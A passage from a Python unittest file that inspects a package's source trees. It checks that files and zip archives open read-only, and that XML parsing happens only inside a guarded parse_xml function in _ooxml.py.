                        if called in ("open", "ZipFile") and kw.arg == "mode":
                            self.assertTrue(isinstance(kw.value, ast.Constant) and kw.value.value in ("r", "rb"),
                                            "%s opens a file for writing" % where)
        self.assertEqual(seen, 4)

    def test_xml_is_parsed_only_by_the_refusing_function(self):
        inside_guard = set()
        for name, tree in self.sources():
            guarded = set()
            for node in ast.walk(tree):
                if name == "_ooxml.py" and isinstance(node, ast.FunctionDef) and node.name == "parse_xml":
                    guarded = {id(n) for n in ast.walk(node)}
            for node in ast.walk(tree):
                if isinstance(node, (ast.Import, ast.ImportFrom)):
                    modules = [a.name for a in node.names] if isinstance(node, ast.Import) else [node.module or ""]
                    for module in modules:
                        self.assertFalse(module.startswith(("xml.dom", "xml.sax")), "%s imports %s" % (name, module))
                elif isinstance(node, ast.Call):
                    func = node.func
                    called = func.attr if isinstance(func, ast.Attribute) else getattr(func, "id", "")
                    if called in self.XML_PARSING:
                        self.assertIn(id(node), guarded, "%s line %d parses XML outside parse_xml" % (name, node.lineno))
                        inside_guard.add(called)
        self.assertEqual(inside_guard, {"ParserCreate", "Parse", "fromstring"})


if __name__ == "__main__":
    unittest.main()
